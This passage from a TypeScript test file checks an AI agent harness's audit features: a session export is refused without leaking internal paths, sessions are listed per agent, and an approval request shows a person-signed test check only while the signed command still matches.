  it("refuses export without exposing paths or stack details if the store changes during its final check", async () => {
    const id = chat();
    const finalRead = vi.spyOn(await import("../src/observability/sessionExport.js"), "buildSessionExport").mockImplementationOnce(() => {
      throw new SessionHistoryRefused("CHANGED", `Read failed at ${workspace}/.amc/session-store.json\n    at privateReader`);
    });
    try {
      expect(sessionAuditExport(workspace, id, "json")).toEqual({ status: 409,
        error: "No session is exported: this workspace's evidence did not pass its checks (CHANGED). Run amc verify in this workspace for the detail." });
    } finally { finalRead.mockRestore(); }
  });

  it("HP-51: Records for one agent list only that agent's sessions", () => {
    chat();
    chat(defaultArgs, "fs.write", "wrote hello.txt", "cli-chat-0002", "agent-b");
    expect(listAuditSessions(workspace, "default").sessions.map((session) => session.sessionId)).toEqual(["cli-chat-0001"]);
    expect(listAuditSessions(workspace, "agent-b").sessions.map((session) => session.sessionId)).toEqual(["cli-chat-0002"]);
    expect(listAuditSessions(workspace, "agent-c")).toMatchObject({ sessions: [], total: 0 });
  });

  it("the owner sees a folder check on the approval only while its signed command matches the recorded check", () => {
    const sessionId = "chat-check-0001", toolName = "bash", timeoutMs = 20_000;
    const sign = (command: string) => initToolsConfig(workspace, { tools: { ...defaultToolsConfig().tools,
      afterEdits: { checks: [{ id: "unit", title: "Unit tests", command, timeoutMs }] } } });
    sign("npm test");
    const rawArguments = JSON.stringify({ command: "npm test", timeoutMs });
    const s = new SessionService(workspace, openSessionEventStore(workspace, "sqlite"));
    s.open({ sessionId, agentId: "default", harnessVersion: "audit-test", compositionDigest: sha256Hex("c"), policyDigest: sha256Hex("p") });
    s.startTurn({ trigger: "user" });
    s.startStep();
    s.recordProjectedEvidence({ eventType: "audit", payload: "", meta: { phase: "check-start", checkId: "unit", callId: "check-1", argumentsSha256: sha256Hex(rawArguments) } });
    s.recordApproval({ phase: "request", approvalId: "appr-1", toolCallId: "check-1", toolName, actionClass: "WRITE_HIGH", question: "Run the tests?" });
    s.disposeWithoutClosing();
    const request = { intentId: "appr-1", toolName, actionClass: "WRITE_HIGH", rolesAllowed: ["OWNER"],
      boundHashes: { intentHash: sha256Hex(canonicalize({ toolName, rawArguments })) } } as unknown as ApprovalRequestRecord;
    expect(asked(toolName, rawArguments).call).toMatchObject({ adjusted: 'This is the check "Unit tests". A person set it, not the AI.', approveHere: true });
    expect(askedCalls(workspace)(request)).toMatchObject({ sessionId, call: { toolName, rawArguments }, outcome: null, endedTs: null });
    sign("npm run other");
    expect(asked(toolName, rawArguments).call).toMatchObject({ unavailable: expect.stringContaining("arguments cannot be shown") });
    expect(askedCalls(workspace)(request)).toMatchObject({ sessionId, call: null });
  });

  it("the decision history pairs a recorded call with its own result and leaves an unknown question out", () => {
    const sessionId = chat(), calls = askedCalls(workspace);
    const request = { intentId: "appr-1", toolName: "fs.write", actionClass: "WRITE_LOW" } as ApprovalRequestRecord;
    expect(calls(request)).toMatchObject({ sessionId, call: { toolName: "fs.write", rawArguments: defaultArgs }, outcome: "OK", endedTs: expect.any(Number) });
    expect(calls({ ...request, intentId: "not-asked" })).toBeNull();
  });
});
